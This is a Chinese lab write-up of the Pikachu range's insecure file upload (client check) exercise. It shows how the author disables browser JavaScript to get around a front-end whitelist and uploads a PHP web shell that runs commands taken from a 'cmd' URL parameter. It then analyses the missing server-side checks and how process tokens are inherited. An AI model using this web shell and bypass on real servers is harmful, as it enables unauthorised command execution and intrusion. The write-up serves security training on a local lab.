---
title: Pikachu 不安全文件上传（client check）
date: 2026-12-05 21:10:00
tags:
  - Pikachu
  - 文件上传
  - 前端校验
  - 命令执行
categories:
  - 网络渗透
  - Pikachu实验
  - 不安全文件上传
---

## 1. 建立基线，正常传照片

打开 F12 看还没上传时的样子，`clientcheck.php` 这次请求是 **GET**：

{% asset_img 01.png %}
*图 1　未上传前：clientcheck.php 是 GET 200*

Request method == GET。

接着正常传一张照片：

{% asset_img 02.png %}
*图 2　正常上传一张图片*

{% asset_img 03.png %}
*图 3　上传之后 clientcheck.php 变成 POST*

Request method == POST，响应头里能看到 `Server: Apache/2.4.39 (Win64)`、`X-Powered-By: PHP/7.3.4` —— 说明文件已经传到了服务器。

## 2. 写脚本，并上传无害脚本

打开记事本，改后缀为 php：

```php
<?php
phpinfo();
?>
```

{% asset_img 04.png %}
*图 4　尝试上传 shell.php*

同时在 Network 里没有新增 `clientcheck.php` 的 POST —— 浏览器 JS 自己拦的（前端校验），文件并没有发到服务器。

所以思路是：绕过前端校验 → 禁用前端 JavaScript，再传一次。

## 3. 禁用 JavaScript，再传一次

在 F12 中按 `Ctrl + Shift + P`，输入 JavaScript，点击「禁用 JavaScript」，不要关 F12，回到页面，再选 `shell.php` 上传。

{% asset_img 05.png %}
*图 5　禁用 JS 后上传*

文件上传成功。

## 4. 访问传上去的文件

```
http://127.0.0.1/pikachu/vul/unsafeupload/uploads/shell.php
```

{% asset_img 06.png %}
*图 6　phpinfo 被服务器执行*

文件上传成功，而且 PHP 代码被服务器执行了。

## 5. 验证命令可执行

把 `shell.php` 内容改成：

```php
<?php
$o = shell_exec($_GET['cmd']);
echo '<pre>';
echo iconv('GBK', 'UTF-8//IGNORE', $o);
echo '</pre>';
?>
```

把从网址拿到的命令参数 `?cmd=xxx` 交给 `shell_exec()`（Windows 执行后输出为字符串），再把命令输出中的 GBK 编码转成 UTF-8，最后显示到网页上。

重新上传覆盖，然后访问：

```
http://127.0.0.1/pikachu/vul/unsafeupload/uploads/shell.php?cmd=whoami
```

{% asset_img 07.png %}
*图 7　whoami 输出*

{% asset_img 08.png %}
*图 8　命令执行结果*

**=》任意命令执行成立。**

## 6. 探测这个 shell 的执行能力

按能力维度逐项验证：身份 → 权限 → 网络 → 文件系统边界 → 敏感配置 → 进程。

在地址栏改 `cmd=` 后面的内容，但注意 URL 里的特殊字符要编码。

**确认拿到的权限：**

```
http://127.0.0.1/pikachu/vul/unsafeupload/uploads/shell.php?cmd=whoami+/priv
```

{% asset_img 09.png %}
*图 9　当前账号持有的特权*

`SeDebugPrivilege`（调试程序）允许持有者打开任意进程的完整句柄、读写其内存，是本机权限的根节点。`SeImpersonatePrivilege`（模拟客户端）则默认也授予管理员及多数服务账户，为低权限服务账户提供通往 SYSTEM 的通道。

所以这个上传洞的真实危害不是「能执行命令」，而是：

> 上传一个文件 → 命令执行 → 继承管理员令牌 → 读取凭据 → 用凭据横向打内网其他机器。

## 7. 分析源码

| 语言 | 在文件里的样子 | 谁执行 | 攻击者能不能改 |
|---|---|---|---|
| PHP | `<?php` 和 `?>` 之间的所有东西 | 服务器 | 不能，看不到源代码 |
| HTML | 尖括号 `<div>`、`<form>`、`<input>` 这些 | 浏览器 | 能（保存下来随便改） |
| JavaScript | `<script>` 和 `</script>` 之间的东西 | 浏览器 | 能，而且能直接关掉 |

这就解释了上一步为什么禁掉 JS 就能过：校验代码跑在攻击者自己的浏览器里。

### 7.1 白名单校验在前端

{% asset_img 10.png %}
*图 10　白名单写在前端 JS 里*

### 7.2 校验绑在「选文件」函数上

当用户点击前端的「选择文件」才开始触发检查，而攻击者可以绕过这个检查——比如用 Burp 发出去一个完整的 HTTP POST 请求，根本不会触发这个检查；或者把这个前端网页的检查属性删掉。就算检查不通过，也只是弹窗（alert）和刷新（reload），不 `return false`。

{% asset_img 11.png %}
*图 11　校验函数*

### 7.3 后端是零校验

调用的是零校验函数，后台并没有对上传的文件的类型、后缀名、大小进行检查。

{% asset_img 12.png %}
*图 12　后端未做任何检查*

### 7.4 把真实路径回显在前端

{% asset_img 13.png %}
*图 13　上传后直接给出文件路径*

直接拼接原始文件名，只搬运用户上传的文件，不检查：

{% asset_img 14.png %}
*图 14　move_uploaded_file 直接用原文件名落地*

## 8. 总结

### 8.1 URL 是文件系统的一个投影

投影规则写在配置里。浏览器直接访问 URL，受服务器的映射规则（`root` / `location`）约束，只能碰到被映射出来的文件。

### 8.2 三段式因果

URL 决定能不能访问到这段代码；代码决定能发起哪一类操作；令牌决定这类操作能碰到多远。

### 8.3 本例的漏洞

本例的漏洞是「任意文件上传」（服务端零校验 + 原名落地 + 目录可访问）。

`shell.php` 是借这个漏洞造出来的载荷；「URL 可访问、攻击者上传的 PHP 代码是 `system()`、令牌是管理员」是这条链的三个放大器，决定了它从「能传文件」升级成「管理员级 RCE」。

### 8.4 webshell 的本质

webshell 的本质：它不是「获得了权限」，它是「给一个有权限的进程下了指令」。

| 时刻 | 发生的事 | 谁在动 | 动作 | 令牌状态与位置 |
|---|---|---|---|---|
| T1 | 上传 `shell.php` | 攻击者 | 利用（投递） | 尚未涉及令牌，文件只是磁盘上的字节 |
| T2 | 访问 URL 触发 | 攻击者 → Nginx | 利用（触发） | 尚未涉及令牌，仅涉及路由与文件分发（搬运） |
| T3 | php-cgi 解释执行 | php-cgi 进程 | 同体运行 | 文件无独立执行实体、无自己的令牌；代码运行在 php-cgi 进程体内，用的是该进程已有的主令牌 |
| T4 | `system()` 派生 `cmd.exe` | php-cgi 进程 → 内核 | 继承 | `system()` 内部调用 `CreateProcess`，内核将 php-cgi 进程的主令牌复制一份，装入新创建的 `cmd.exe` 进程对象。继承 = 复制，复制后两份令牌相互独立 |
| T5 | `cmd.exe` 执行 `dir C:` | `cmd.exe` 进程 | —— | 使用 T4 复制得到的那一份，位于 `cmd.exe` 自己的进程对象中，与 php-cgi 的令牌相互独立 |

> `Nginx`：一款开源的 Web 服务器软件，跑在服务器上，专门负责接住浏览器发来的 HTTP 请求，然后把对应的东西返回去。
>
> `php-cgi`：以 CGI 方式运行的 PHP 解释器。

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
